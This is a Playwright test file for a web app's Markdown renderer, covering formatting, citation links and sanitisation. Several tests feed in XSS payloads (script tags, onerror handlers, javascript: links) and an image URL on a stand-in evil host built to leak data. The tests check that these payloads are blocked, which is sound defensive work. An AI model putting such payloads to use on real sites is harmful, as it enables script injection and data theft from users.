// Browser tests for app/static/markdown.js (Markdown rendering, sanitizing, citations).
// Run: node tests/browser/markdown.test.js   (needs Node + Playwright with Chromium)
// pytest runs this via tests/test_markdown_browser.py when Node and Playwright are available.
const path = require("path");
const assert = require("assert");
const { chromium } = require("playwright");

const STATIC = path.join(__dirname, "..", "..", "app", "static");

const SOURCES = [
  { n: 1, document_id: "doc1", filename: "plan.pdf", page: 2, snippet: "..." },
  { n: 2, document_id: "doc2", filename: "notes.txt", page: null, snippet: "..." },
];

const cases = [];
const test = (name, fn) => cases.push([name, fn]);

// Render `md` in the page and return facts about the result.
async function render(page, md, sources = null) {
  return page.evaluate(([md, sources]) => {
    const el = document.createElement("div");
    el.className = "msg assistant";
    document.body.replaceChildren(el);
    Markdown.render(el, md, sources);
    const q = (s) => [...el.querySelectorAll(s)];
    return {
      html: el.innerHTML,
      text: el.textContent,
      tags: q("*").map((n) => n.tagName.toLowerCase()),
      links: q("a").map((a) => ({ href: a.getAttribute("href"), text: a.textContent, target: a.target,
                                    rel: a.rel, cls: a.className })),
      attrs: q("*").flatMap((n) => [...n.attributes].map((a) => a.name)),
    };
  }, [md, sources]);
}

test("renders common Markdown", async (page) => {
  const r = await render(page, [
    "# Title", "Some **bold** and *italic* and `code`.", "",
    "- one", "- two", "", "1. first", "2. second", "",
    "> quoted", "", "| A | B |", "|---|---|", "| 1 | 2 |", "",
    "```python", "print('hi')", "```", "", "[docs](https://example.com/page)", "", "---",
  ].join("\n"));
  for (const t of ["h1", "strong", "em", "code", "ul", "ol", "li", "blockquote", "table", "th", "td", "pre", "hr"]) {
    assert(r.tags.includes(t), `missing <${t}>`);
  }
  assert(r.html.includes('class="table-wrap"'), "table not wrapped for scrolling");
  assert(r.tags.includes("button") && r.text.includes("Copy"), "no copy button on code block");
  const link = r.links.find((l) => l.text === "docs");
  assert.equal(link.href, "https://example.com/page");
  assert.equal(link.target, "_blank");
  assert(link.rel.includes("noopener") && link.rel.includes("noreferrer"));
});

test("single line breaks are kept", async (page) => {
  const r = await render(page, "line one\nline two");
  assert(r.tags.includes("br"));
});

test("raw HTML is shown as text, never run", async (page) => {
  const evil = [
    '<img src=x onerror="window.__pwned=1">',
    "<script>window.__pwned=1</script>",
    '<a href="javascript:window.__pwned=1">click</a>',
    '<iframe src="https://evil.example"></iframe>',
    "<style>body{display:none}</style>",
    '<div onclick="window.__pwned=1" style="position:fixed">x</div>',
  ].join("\n\n");
  const r = await render(page, evil);
  for (const t of ["img", "script", "iframe", "style"]) assert(!r.tags.includes(t), `<${t}> got through`);
  assert(!r.attrs.some((a) => a.startsWith("on")), "event handler attribute got through");
  assert(!r.attrs.includes("style"), "style attribute got through");
  assert(r.text.includes("<script>"), "raw HTML should be visible as text");
  assert(!r.links.some((l) => (l.href || "").startsWith("javascript:")));
  assert.equal(await page.evaluate(() => window.__pwned), undefined);
});

test("Markdown links can't run code", async (page) => {
  const r = await render(page, "[a](javascript:window.__pwned=1) [b](data:text/html,<script>1</script>) [c](vbscript:x)");
  for (const l of r.links) {
    assert(!/^(javascript|data|vbscript):/i.test(l.href || ""), `unsafe href kept: ${l.href}`);
  }
});

test("images are never loaded, only linked", async (page) => {
  const requests = [];
  page.on("request", (req) => requests.push(req.url()));
  const r = await render(page, "Here: ![secret chart](https://evil.example/x.png?leak=SECRET)");
  await page.waitForTimeout(300);
  assert(!r.tags.includes("img"), "image element created");
  assert(!requests.some((u) => u.includes("evil.example")), "image was fetched");
  const link = r.links.find((l) => l.href.includes("evil.example"));
  assert(link && link.text.includes("secret chart") && link.target === "_blank");
});

test("model can't add classes or ids (e.g. fake citations)", async (page) => {
  const r = await render(page, '<a class="cite" id="x" href="https://evil.example">[1]</a>');
  assert(!r.attrs.includes("class") || !r.links.some((l) => l.cls === "cite"));
});

test("citations become links, but not in code or other links", async (page) => {
  const md = [
    "Budget is $48,000 [1]. Hiring cap [2]. Both: [1, 2] and [1][2].",
    "Not a source: [7]. Array: `arr[1]` and arr[1].",
    "```", "x = list[1]", "```",
    "[see [1]](https://example.com)",
  ].join("\n");
  const r = await render(page, md, SOURCES);
  const cites = r.links.filter((l) => l.cls === "cite");
  assert.deepEqual(cites.map((c) => c.text), ["[1]", "[2]", "[1]", "[2]", "[1]", "[2]"]);
  assert.equal(cites[0].href, "/api/documents/doc1/file#page=2");
  assert.equal(cites[1].href, "/api/documents/doc2/file");
  assert(r.text.includes("[7]") && r.text.includes("arr[1]") && r.text.includes("list[1]"));
});

test("citations inside formatting still link", async (page) => {
  const r = await render(page, "**Key fact [1]** and *also [2]*", SOURCES);
  assert.equal(r.links.filter((l) => l.cls === "cite").length, 2);
});

test("unfinished Markdown while streaming doesn't break", async (page) => {
  for (const partial of ["```py\nprint(", "| A | B |\n|--", "**bold", "- item\n- ", "[link](http"]) {
    const r = await render(page, partial);
    assert(typeof r.html === "string");
  }
});

(async () => {
  const browser = await chromium.launch();
  const page = await browser.newPage();
  await page.setContent("<!doctype html><html><body></body></html>");
  for (const f of ["vendor/purify.min.js", "vendor/marked.umd.js", "markdown.js"]) {
    await page.addScriptTag({ path: path.join(STATIC, f) });
  }
  const errors = [];
  page.on("pageerror", (e) => errors.push(e.message));
  let failed = 0;
  for (const [name, fn] of cases) {
    try {
      await fn(page);
      console.log(`ok   ${name}`);
    } catch (e) {
      failed++;
      console.log(`FAIL ${name}\n     ${e.message}`);
    }
  }
  if (errors.length) { failed++; console.log("FAIL page errors:", errors); }
  await browser.close();
  console.log(`${cases.length - failed}/${cases.length} passed`);
  process.exit(failed ? 1 : 0);
})();
